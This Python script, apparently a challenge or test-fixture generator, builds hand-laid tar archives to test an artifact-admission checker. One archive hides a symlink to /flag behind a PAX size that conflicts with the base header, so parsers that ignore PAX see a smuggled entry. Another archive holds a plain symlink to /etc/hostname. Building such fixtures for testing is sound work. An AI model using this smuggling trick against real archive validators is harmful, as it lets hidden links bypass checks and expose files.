#!/usr/bin/env python3
"""制品包构造器：生成正常/含链接/双视图差异/无 PAX 对照四类 tar（字节级手工布局）。"""
import sys, tarfile, io

B = 512

def header(name, size, typeflag=b"0", linkname=b"", mtime=1765000000):
    h = bytearray(B)
    def put(off, data, ln):
        data = data[:ln]
        h[off:off + len(data)] = data
    put(0, name.encode(), 100)
    put(100, b"0000644\0", 8)
    put(108, b"0000000\0", 8)
    put(116, b"0000000\0", 8)
    put(124, ("%011o\0" % size).encode(), 12)
    put(136, ("%011o\0" % mtime).encode(), 12)
    h[148:156] = b"        "
    put(156, typeflag, 1)
    put(157, linkname.encode() if isinstance(linkname, str) else linkname, 100)
    put(257, b"ustar\0", 6)
    put(263, b"00", 2)
    put(265, b"ingot\0", 32)
    put(297, b"ingot\0", 32)
    h[148:156] = ("%06o\0 " % sum(h)).encode()
    return bytes(h)

def pax_records(recs):
    out = b""
    for k, v in recs.items():
        body = (" %s=%s\n" % (k, v)).encode()
        n = len(body) + len(str(len(body) + 1))
        while True:
            line = (str(n).encode() + body)
            if len(line) == n: break
            n = len(line)
        out += line
    return out

def pad(data):
    return data + b"\0" * ((B - len(data) % B) % B)

def normal(out):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, text in [("docs/readme.txt", b"Ingot Repo release bundle.\n"),
                           ("src/version.txt", b"ingot-core 1.4.2\n")]:
            ti = tarfile.TarInfo(name)
            ti.size = len(text)
            tf.addfile(ti, io.BytesIO(text))
    open(out, "wb").write(buf.getvalue())

def direct_link(out):
    # 含可见符号链接：准入校验应拒绝
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        ti = tarfile.TarInfo("docs/readme.txt")
        data = b"placeholder\n"
        ti.size = len(data)
        tf.addfile(ti, io.BytesIO(data))
        ln = tarfile.TarInfo("docs/usage.txt")
        ln.type = tarfile.SYMTYPE
        ln.linkname = "/etc/hostname"
        tf.addfile(ln)
    open(out, "wb").write(buf.getvalue())

def smuggle(out, with_pax=True):
    # notes.txt 基头 size=8（非零），PAX 声明 size=2048：
    # 遵循 PAX 的解析器跳过 2048 字节数据区；基头非零时忽略 PAX 的解析器
    # 只推进 512 字节，把数据区第二块解析为隐藏条目 docs/usage.txt（符号链接）。
    content = b"release\n" + b"\0" * (B - 8)          # 数据区第 1 块
    hidden = header("docs/usage.txt", 0, b"2", "/flag")  # 数据区第 2 块
    region = content + hidden + b"\0" * (2 * B)         # 共 2048 字节
    parts = []
    if with_pax:
        recs = pax_records({"size": "2048"})
        parts += [header("PaxHeaders/notes.txt", len(recs), b"x"), pad(recs)]
    parts += [header("notes.txt", 8, b"0"), region, b"\0" * (2 * B)]
    open(out, "wb").write(b"".join(parts))

def crafted(out):
    smuggle(out, with_pax=True)

def nopax(out):
    smuggle(out, with_pax=False)

kind, out = sys.argv[1], sys.argv[2]
{"normal": normal, "link": direct_link, "crafted": crafted, "nopax": nopax}[kind](out)
